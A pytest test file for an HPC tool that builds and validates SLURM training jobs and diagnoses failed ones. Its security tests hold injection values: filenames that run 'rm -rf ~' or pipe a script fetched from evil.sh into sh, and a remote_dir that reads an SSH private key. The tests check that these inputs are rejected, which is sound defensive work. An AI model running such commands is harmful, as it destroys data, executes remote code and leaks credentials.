"""Tests for src/tools/training_code_hpc.py.

The SSH side is mocked (patching the connection factory, mirroring test_hpc.py);
the SLURM-building and log-parsing sides are real. `monkeypatch.chdir(tmp_path)`
keeps any written `outputs/` SLURM file inside the temp dir. The pure log-parser
`_diagnose_logs` is unit-tested directly (no SSH).
"""

from __future__ import annotations

from pathlib import Path
from unittest.mock import MagicMock, patch

import pytest

from src.tools.algorithms import canonical_algorithm
from src.tools.training_code_hpc import (
    _diagnose_logs,
    _slurm_sanity,
    diagnose_job_failure,
    dryrun_training_script,
    generate_training_slurm,
    validate_slurm_script,
)


@pytest.mark.unit
@pytest.mark.parametrize(
    ("stem", "expected"),
    [
        ("cgan_cnn_2d", "cgan_cnn_2d"),
        ("cgan_cnn_2d_candidate", "cgan_cnn_2d"),
        # write_training_script's versioned stem.
        ("cgan_cnn_2d_candidate_20260616_120000_123_0", "cgan_cnn_2d"),
        ("diffusion_2d_cond_candidate_20260616_120000_123_0", "diffusion_2d_cond"),
        # Unknown / unsupported stems get no canonical id (caller rejects).
        ("my_run_v2", None),
        ("train", None),
        # A bare 'cgan' must NOT match the longer 'cgan_cnn_2d'.
        ("cgan", None),
    ],
)
def test_canonical_algorithm(stem: str, expected: str | None) -> None:
    assert canonical_algorithm(stem) == expected


_VALID_SLURM = (
    "#!/bin/bash\n"
    "#SBATCH --job-name=test\n"
    "#SBATCH --time=00:45:00\n"
    "source ~/venvs/engiai/bin/activate\n"
    "python $HOME/training_scripts/run.py --seed 1\n"
)

_CANDIDATE = "print('a stand-in for a filled-in training script')\n"


def _write_candidate(tmp_path: Path, name: str = "cgan_cnn_2d_candidate.py") -> Path:
    path = tmp_path / name
    path.write_text(_CANDIDATE)
    return path


@pytest.fixture
def mock_conn():
    conn = MagicMock()
    conn.run_command.return_value = ""
    return conn


@pytest.mark.unit
def test_generate_training_slurm_uploads_and_writes_slurm(
    tmp_path, monkeypatch, mock_conn
):
    monkeypatch.chdir(tmp_path)
    candidate = _write_candidate(tmp_path)

    with patch(
        "src.tools.training_code_hpc.create_hpc_connection", return_value=mock_conn
    ):
        result = generate_training_slurm.invoke(
            {
                "script_path": str(candidate),
                "seed": 3,
                "n_epochs": 5,
                "host_alias": "euler",
            }
        )

    assert result["success"] is True
    # algorithm is the *canonical* engiopt id (not the literal stem), so the
    # wandb artifact matches what evaluate_model downloads.
    assert result["algorithm"] == "cgan_cnn_2d"
    # The uploaded file keeps its real (candidate) name; only --algo is canonical.
    assert result["remote_script"] == "$HOME/training_scripts/cgan_cnn_2d_candidate.py"

    # The candidate was uploaded to the remote scripts dir.
    mock_conn.run_command.assert_called_once_with("mkdir -p ~/training_scripts")
    mock_conn.put_file.assert_called_once_with(
        str(candidate), "~/training_scripts/cgan_cnn_2d_candidate.py"
    )

    # The SLURM file was written locally and runs the uploaded file with the
    # mandatory tracking/save flags and the requested seed/epochs.
    slurm_path = Path(result["slurm_file"])
    assert slurm_path.exists()
    assert slurm_path.parent == Path("outputs")
    body = slurm_path.read_text()
    assert "$HOME/training_scripts/cgan_cnn_2d_candidate.py" in body
    # --algo pins args.algo to the canonical id so the trained artifact is the
    # one evaluate_model scores (not a stale baseline).
    assert "--algo cgan_cnn_2d" in body
    assert "--track" in body
    assert "--save-model" in body
    assert "--seed 3" in body
    assert "--n-epochs 5" in body
    assert '--problem-id "beams2d"' in body
    # The run executes from an isolated per-(script, seed) dir keyed on the
    # versioned candidate stem (NOT the canonical algorithm), so concurrent runs
    # of the same (algorithm, seed) don't race on local checkpoints/images. The
    # artifact name (--algo above) stays canonical -- the two are decoupled.
    assert "engiai_training/cgan_cnn_2d_candidate_seed3" in body
    assert "cd ${SCRATCH:-$HOME}/engiai_training/cgan_cnn_2d_candidate_seed3" in body


@pytest.mark.unit
def test_generate_training_slurm_algorithm_canonicalized_from_filename(
    tmp_path, monkeypatch, mock_conn
):
    """The returned algorithm is the canonical engiopt id, inferred from the stem.

    A ``diffusion_2d_cond_candidate.py`` candidate resolves to ``diffusion_2d_cond``
    (the SUPPORTED_ALGORITHMS prefix), which drives ``--algo``, the wandb artifact,
    and the local SLURM filename.
    """
    monkeypatch.chdir(tmp_path)
    candidate = _write_candidate(tmp_path, name="diffusion_2d_cond_candidate.py")

    with patch(
        "src.tools.training_code_hpc.create_hpc_connection", return_value=mock_conn
    ):
        result = generate_training_slurm.invoke(
            {"script_path": str(candidate), "host_alias": "euler"}
        )

    assert result["algorithm"] == "diffusion_2d_cond"
    assert "--algo diffusion_2d_cond" in result["command"]
    # Default epochs (100, matching the official baselines) flow into the command
    # when not overridden (TRAINING_CODE_EPOCHS unset).
    assert "--n-epochs 100" in result["command"]
    # Local SLURM filename keyed on the versioned stem (isolation), while the
    # returned algorithm / --algo stay canonical (artifact identity).
    assert (
        Path(result["slurm_file"]).name
        == "train_diffusion_2d_cond_candidate_beams2d_seed1.slurm"
    )


@pytest.mark.unit
def test_generate_training_slurm_wandb_project_isolation(
    tmp_path, monkeypatch, mock_conn
):
    """TRAINING_CODE_WANDB_PROJECT threads --wandb-project into the training command
    so each matrix cell logs to its own project (seed_N aliases can't clobber). Unset
    -> no flag, so the training script keeps its default 'engiopt' project."""
    monkeypatch.chdir(tmp_path)
    candidate = _write_candidate(tmp_path)

    with patch(
        "src.tools.training_code_hpc.create_hpc_connection", return_value=mock_conn
    ):
        # Unset -> no --wandb-project flag (single-run behaviour unchanged).
        monkeypatch.delenv("TRAINING_CODE_WANDB_PROJECT", raising=False)
        r0 = generate_training_slurm.invoke(
            {"script_path": str(candidate), "host_alias": "euler"}
        )
        assert "--wandb-project" not in r0["command"]

        # Set -> the value is passed on the CLI (overrides the script's env-ignored
        # wandb.init(project=args.wandb_project) default).
        monkeypatch.setenv("TRAINING_CODE_WANDB_PROJECT", "engiopt-t6-gpt")
        r1 = generate_training_slurm.invoke(
            {"script_path": str(candidate), "host_alias": "euler"}
        )
        assert '--wandb-project "engiopt-t6-gpt"' in r1["command"]
        body = Path(r1["slurm_file"]).read_text()
        assert '--wandb-project "engiopt-t6-gpt"' in body


@pytest.mark.unit
def test_generate_training_slurm_rejects_non_canonical_filename(
    tmp_path, monkeypatch, mock_conn
):
    """A candidate not named after a supported algorithm is rejected -- training it
    would upload an artifact evaluate_model could never resolve (the bug this fix
    closes). The error names the expected ``<algo>_candidate.py`` convention and
    nothing is uploaded."""
    monkeypatch.chdir(tmp_path)
    candidate = _write_candidate(tmp_path, name="my_run_v2.py")

    with patch(
        "src.tools.training_code_hpc.create_hpc_connection", return_value=mock_conn
    ):
        result = generate_training_slurm.invoke(
            {"script_path": str(candidate), "host_alias": "euler"}
        )

    assert result["success"] is False
    assert "canonical engiopt algorithm" in result["error"]
    assert "<algo>_candidate.py" in result["error"]
    mock_conn.put_file.assert_not_called()


@pytest.mark.unit
def test_versioned_write_stem_canonicalizes_to_algorithm_and_slurm_file(
    tmp_path, monkeypatch, mock_conn
):
    """write_training_script's versioned stem canonicalizes to the algorithm id.

    write_training_script timestamps the filename
    (``cgan_cnn_2d_candidate_<ts>.py``); generate_training_slurm canonicalizes that
    to ``cgan_cnn_2d`` for --algo / the wandb artifact / the local SLURM filename,
    while the *uploaded file* keeps its versioned name (so iterations stay distinct
    on disk for audit). This is the handoff that makes evaluate_model score the
    artifact this run trained rather than a stale baseline.
    """
    from src.tools.training_code_gen import write_training_script

    monkeypatch.chdir(tmp_path)

    write_result = write_training_script.invoke(
        {"code": "print('x')\n", "filename": "cgan_cnn_2d_candidate.py"}
    )
    script_path = write_result["script_path"]
    versioned_stem = Path(script_path).stem
    # Sanity: write actually versioned the stem.
    assert versioned_stem.startswith("cgan_cnn_2d_candidate_")
    assert versioned_stem != "cgan_cnn_2d_candidate"

    with patch(
        "src.tools.training_code_hpc.create_hpc_connection", return_value=mock_conn
    ):
        gen_result = generate_training_slurm.invoke(
            {"script_path": script_path, "host_alias": "euler"}
        )

    assert gen_result["success"] is True
    # The handoff: algorithm is the canonical id (the wandb artifact is
    # {problem_id}_cgan_cnn_2d_<type> -- what evaluate_model downloads).
    assert gen_result["algorithm"] == "cgan_cnn_2d"
    assert "--algo cgan_cnn_2d" in gen_result["command"]
    # The versioned stem (NOT the canonical id) keys the local SLURM filename and
    # the remote run path, so iterations stay distinct on disk / on the cluster.
    assert (
        Path(gen_result["slurm_file"]).name
        == f"train_{versioned_stem}_beams2d_seed1.slurm"
    )
    assert gen_result["remote_script"] == f"$HOME/training_scripts/{versioned_stem}.py"


@pytest.mark.unit
def test_generate_training_slurm_build_failure_does_not_upload(
    tmp_path, monkeypatch, mock_conn
):
    """SLURM build happens before the upload -- a build failure strands nothing.

    The pure SLURM-generation runs first, so if it fails the candidate was never
    uploaded (no orphaned remote file to clean up or re-upload).
    """
    monkeypatch.chdir(tmp_path)
    candidate = _write_candidate(tmp_path)

    with (
        patch(
            "src.tools.training_code_hpc._build_slurm_script",
            side_effect=RuntimeError("slurm build boom"),
        ),
        patch(
            "src.tools.training_code_hpc.create_hpc_connection", return_value=mock_conn
        ),
        pytest.raises(RuntimeError, match="slurm build boom"),
    ):
        generate_training_slurm.invoke(
            {"script_path": str(candidate), "host_alias": "euler"}
        )

    mock_conn.put_file.assert_not_called()


@pytest.mark.unit
@pytest.mark.parametrize(
    "bad_name",
    ["evil; rm -rf ~.py", "my model.py", "x.py;curl evil.sh|sh", "$(whoami).py"],
)
def test_generate_training_slurm_rejects_unsafe_filename(
    tmp_path, monkeypatch, mock_conn, bad_name
):
    """A filename with spaces/shell metacharacters is rejected before any upload.

    The filename is interpolated into the bash command sbatch runs, so an unsafe
    one could break or hijack it. Reject it -- and never connect/upload.
    """
    monkeypatch.chdir(tmp_path)
    candidate = _write_candidate(tmp_path, name=bad_name)

    with patch(
        "src.tools.training_code_hpc.create_hpc_connection", return_value=mock_conn
    ) as factory:
        result = generate_training_slurm.invoke(
            {"script_path": str(candidate), "host_alias": "euler"}
        )

    assert result["success"] is False
    assert "Unsafe training script filename" in result["error"]
    # Rejected before touching the cluster.
    factory.assert_not_called()
    mock_conn.put_file.assert_not_called()


@pytest.mark.unit
def test_generate_training_slurm_rejects_unsafe_problem_id(
    tmp_path, monkeypatch, mock_conn
):
    """A problem_id with shell metacharacters is rejected before any upload."""
    monkeypatch.chdir(tmp_path)
    candidate = _write_candidate(tmp_path)

    with patch(
        "src.tools.training_code_hpc.create_hpc_connection", return_value=mock_conn
    ) as factory:
        result = generate_training_slurm.invoke(
            {
                "script_path": str(candidate),
                "problem_id": 'beams2d"; rm -rf ~; "',
                "host_alias": "euler",
            }
        )

    assert result["success"] is False
    assert "Unsafe problem_id" in result["error"]
    factory.assert_not_called()
    mock_conn.put_file.assert_not_called()


@pytest.mark.unit
def test_generate_training_slurm_missing_file(tmp_path):
    result = generate_training_slurm.invoke(
        {"script_path": str(tmp_path / "nope.py"), "host_alias": "euler"}
    )
    assert result["success"] is False
    assert "not found" in result["error"]


@pytest.mark.unit
def test_generate_training_slurm_upload_failure_is_structured(tmp_path, monkeypatch):
    """An SSH/upload error returns a structured failure, not a crash."""
    monkeypatch.chdir(tmp_path)
    candidate = _write_candidate(tmp_path)

    failing = MagicMock()
    failing.run_command.side_effect = RuntimeError("ssh unreachable")

    with patch(
        "src.tools.training_code_hpc.create_hpc_connection", return_value=failing
    ):
        result = generate_training_slurm.invoke(
            {"script_path": str(candidate), "host_alias": "euler"}
        )

    assert result["success"] is False
    assert "Failed to upload" in result["error"]
    assert result["host_alias"] == "euler"
    # outputs/ is created only after a successful upload, so on failure it is
    # never written. tmp_path is fresh per test, so this is hermetic.
    assert not (tmp_path / "outputs").exists()


# --- validate_slurm_script --------------------------------------------------


@pytest.mark.unit
def test_slurm_sanity_flags_structural_problems():
    assert _slurm_sanity(_VALID_SLURM) == []
    issues = _slurm_sanity("just some text\n")
    assert any("shebang" in i for i in issues)
    assert any("#SBATCH" in i for i in issues)
    assert any("python" in i for i in issues)


@pytest.mark.unit
def test_slurm_sanity_python_in_comment_does_not_count():
    """A `# python` mention in a comment must not satisfy the python check."""
    commented = "#!/bin/bash\n#SBATCH --job-name=x\n# remember to run python later\n"
    assert any("python" in i for i in _slurm_sanity(commented))


@pytest.mark.unit
def test_slurm_sanity_accepts_python_after_shell_separators():
    """Our real command runs python after `mkdir && cd &&`, not at line start."""
    realistic = (
        "#!/bin/bash\n"
        "#SBATCH --job-name=x\n"
        "mkdir -p $SCRATCH/run && cd $SCRATCH/run && python $HOME/x.py --seed 1\n"
    )
    assert _slurm_sanity(realistic) == []


@pytest.mark.unit
def test_validate_slurm_script_sanity_failure_skips_ssh(tmp_path, mock_conn):
    """A structurally invalid script fails locally without connecting."""
    bad = tmp_path / "bad.slurm"
    bad.write_text("echo hello\n")

    with patch(
        "src.tools.training_code_hpc.create_hpc_connection", return_value=mock_conn
    ) as factory:
        result = validate_slurm_script.invoke({"slurm_file": str(bad)})

    assert result["success"] is False
    assert result["checks"]["sanity"]["ok"] is False
    factory.assert_not_called()


@pytest.mark.unit
def test_validate_slurm_script_test_only_pass(tmp_path):
    slurm = tmp_path / "train.slurm"
    slurm.write_text(_VALID_SLURM)

    conn = MagicMock()
    # mkdir -> "", then sbatch --test-only -> acceptance message.
    conn.run_command.side_effect = [
        "",  # mkdir
        "sbatch: Job 999 to start at 2026-05-29T12:00:00",  # sbatch --test-only
        "",  # rm cleanup
    ]

    with patch("src.tools.training_code_hpc.create_hpc_connection", return_value=conn):
        result = validate_slurm_script.invoke(
            {"slurm_file": str(slurm), "host_alias": "euler"}
        )

    assert result["success"] is True
    assert result["checks"]["sanity"]["ok"] is True
    assert result["checks"]["test_only"]["ok"] is True
    assert "Job 999" in result["checks"]["test_only"]["detail"]
    # The staged copy is removed after validation.
    assert any("rm -f" in c.args[0] for c in conn.run_command.call_args_list)


@pytest.mark.unit
def test_validate_slurm_script_test_only_rejection(tmp_path):
    slurm = tmp_path / "train.slurm"
    slurm.write_text(_VALID_SLURM)

    conn = MagicMock()
    # mkdir ok; sbatch --test-only exits non-zero -> run_command raises; then
    # the finally-clause rm cleanup runs.
    conn.run_command.side_effect = [
        "",  # mkdir
        RuntimeError("SSH command failed\nError: sbatch: error: invalid partition"),
        "",  # rm cleanup (in finally)
    ]

    with patch("src.tools.training_code_hpc.create_hpc_connection", return_value=conn):
        result = validate_slurm_script.invoke(
            {"slurm_file": str(slurm), "host_alias": "euler"}
        )

    assert result["success"] is False
    assert result["checks"]["test_only"]["ok"] is False
    assert "sbatch: error" in result["checks"]["test_only"]["detail"]
    # Cleanup still runs even when validation failed.
    assert any("rm -f" in c.args[0] for c in conn.run_command.call_args_list)


@pytest.mark.unit
def test_validate_slurm_script_missing_file(tmp_path):
    result = validate_slurm_script.invoke(
        {"slurm_file": str(tmp_path / "nope.slurm"), "host_alias": "euler"}
    )
    assert result["success"] is False
    # Same shape as every other path: a failed file_found check + host_alias,
    # so callers never KeyError on result["checks"] / result["host_alias"].
    assert result["checks"]["file_found"]["ok"] is False
    assert result["host_alias"] == "euler"
    assert "not found" in result["message"]


@pytest.mark.unit
def test_validate_slurm_script_returns_uniform_shape(tmp_path):
    """Every return path carries success, checks, host_alias, and message."""
    bad = tmp_path / "bad.slurm"
    bad.write_text("echo hello\n")  # fails sanity, no SSH
    result = validate_slurm_script.invoke(
        {"slurm_file": str(bad), "host_alias": "euler"}
    )
    assert {"success", "checks", "host_alias", "message"} <= set(result)
    assert result["host_alias"] == "euler"


# --- dryrun_training_script -------------------------------------------------


@pytest.mark.unit
def test_dryrun_training_script_builds_one_epoch_and_submits(
    tmp_path, monkeypatch, mock_conn
):
    monkeypatch.chdir(tmp_path)
    candidate = _write_candidate(tmp_path)
    mock_conn.submit_job.return_value = "54321"

    with patch(
        "src.tools.training_code_hpc.create_hpc_connection", return_value=mock_conn
    ) as factory:
        result = dryrun_training_script.invoke(
            {"script_path": str(candidate), "seed": 2, "host_alias": "euler"}
        )

    assert result["success"] is True
    assert result["job_id"] == "54321"
    # The dryrun is one epoch; --algo is canonical, the local filename uses the
    # versioned stem (here the plain candidate stem) for isolation.
    assert "--n-epochs 1" in result["command"]
    assert "--algo cgan_cnn_2d" in result["command"]
    assert (
        Path(result["slurm_file"]).name
        == "dryrun_cgan_cnn_2d_candidate_beams2d_seed2.slurm"
    )
    mock_conn.submit_job.assert_called_once_with(result["slurm_file"])
    # Upload and submit share one SSH connection (no second handshake).
    factory.assert_called_once()


@pytest.mark.unit
def test_dryrun_training_script_validation_failure_does_not_submit(tmp_path, mock_conn):
    """A prep failure (missing file) returns early without submitting."""
    result = dryrun_training_script.invoke(
        {"script_path": str(tmp_path / "nope.py"), "host_alias": "euler"}
    )
    assert result["success"] is False
    assert "not found" in result["error"]
    mock_conn.submit_job.assert_not_called()


@pytest.mark.unit
def test_dryrun_training_script_submit_failure_is_structured(tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    candidate = _write_candidate(tmp_path)

    conn = MagicMock()
    conn.run_command.return_value = ""
    conn.submit_job.side_effect = RuntimeError("sbatch rejected")

    with patch("src.tools.training_code_hpc.create_hpc_connection", return_value=conn):
        result = dryrun_training_script.invoke(
            {"script_path": str(candidate), "host_alias": "euler"}
        )

    assert result["success"] is False
    assert "submission failed" in result["error"]


# --- diagnose_job_failure: pure log parser ----------------------------------


@pytest.mark.unit
@pytest.mark.parametrize(
    ("log", "expected"),
    [
        ("RuntimeError: CUDA out of memory. Tried to allocate 2GB", "gpu_oom"),
        ("torch.cuda.OutOfMemoryError: tried to allocate", "gpu_oom"),
        ("ModuleNotFoundError: No module named 'engiopt'", "missing_dependency"),
        ("RuntimeError: mat1 and mat2 shapes cannot be multiplied", "shape_mismatch"),
        ("wandb: ERROR Run initialization has timed out", "wandb"),
        ("FileNotFoundError: No such file or directory: 'data.npy'", "missing_file"),
    ],
)
def test_diagnose_logs_matches_signature(log, expected):
    diagnoses = _diagnose_logs("FAILED", log)
    categories = [d["category"] for d in diagnoses]
    assert expected in categories


@pytest.mark.unit
def test_diagnose_logs_cpu_memory_error_is_not_gpu_oom():
    """A bare CPU MemoryError must not be misdiagnosed as GPU OOM."""
    log = "Traceback (most recent call last):\n  File x\nMemoryError\n"
    categories = [d["category"] for d in _diagnose_logs("FAILED", log)]
    assert "gpu_oom" not in categories
    # It falls through to the generic-traceback bucket instead.
    assert "python_exception" in categories


@pytest.mark.unit
def test_diagnose_logs_state_based_walltime_and_oom():
    assert _diagnose_logs("TIMEOUT", "")[0]["category"] == "walltime"
    assert any(d["category"] == "host_oom" for d in _diagnose_logs("OUT_OF_MEMORY", ""))
    assert any(
        d["category"] == "host_oom"
        for d in _diagnose_logs("FAILED", "slurmstepd: error: oom-kill event")
    )


@pytest.mark.unit
def test_diagnose_logs_generic_traceback_fallback():
    log = "Traceback (most recent call last):\n  File x\nValueError: weird\n"
    diagnoses = _diagnose_logs("FAILED", log)
    assert diagnoses[0]["category"] == "python_exception"


@pytest.mark.unit
def test_diagnose_logs_no_signature_is_empty():
    assert _diagnose_logs("COMPLETED", "Training complete!\n") == []


# --- diagnose_job_failure: tool ---------------------------------------------


@pytest.mark.unit
def test_diagnose_job_failure_rejects_non_numeric_job_id():
    result = diagnose_job_failure.invoke(
        {"job_id": "123; rm -rf ~", "host_alias": "euler"}
    )
    assert result["success"] is False
    assert "Invalid job id" in result["error"]


@pytest.mark.unit
def test_diagnose_job_failure_rejects_unsafe_remote_dir(mock_conn):
    """remote_dir is interpolated into a shell command, so reject metacharacters."""
    with patch(
        "src.tools.training_code_hpc.create_hpc_connection", return_value=mock_conn
    ) as factory:
        result = diagnose_job_failure.invoke(
            {
                "job_id": "777",
                "remote_dir": "$(cat ~/.ssh/id_rsa)",
                "host_alias": "euler",
            }
        )
    assert result["success"] is False
    assert "Unsafe remote_dir" in result["error"]
    factory.assert_not_called()


@pytest.mark.unit
def test_diagnose_job_failure_parses_state_and_signature():
    conn = MagicMock()
    # First run_command -> sacct; second -> concatenated logs.
    conn.run_command.side_effect = [
        "FAILED|1:0",
        "Traceback...\nRuntimeError: CUDA out of memory\n----- STDOUT -----\n",
    ]

    with patch("src.tools.training_code_hpc.create_hpc_connection", return_value=conn):
        result = diagnose_job_failure.invoke({"job_id": "777", "host_alias": "euler"})

    assert result["success"] is True
    assert result["state"] == "FAILED"
    assert result["exit_code"] == "1:0"
    assert result["likely_cause"] == "gpu_oom"
    assert "CUDA out of memory" in result["log_excerpt"]


@pytest.mark.unit
def test_diagnose_job_failure_ssh_error_is_structured():
    conn = MagicMock()
    conn.run_command.side_effect = RuntimeError("connection refused")

    with patch("src.tools.training_code_hpc.create_hpc_connection", return_value=conn):
        result = diagnose_job_failure.invoke({"job_id": "777", "host_alias": "euler"})

    assert result["success"] is False
    assert "Failed to fetch job logs" in result["error"]
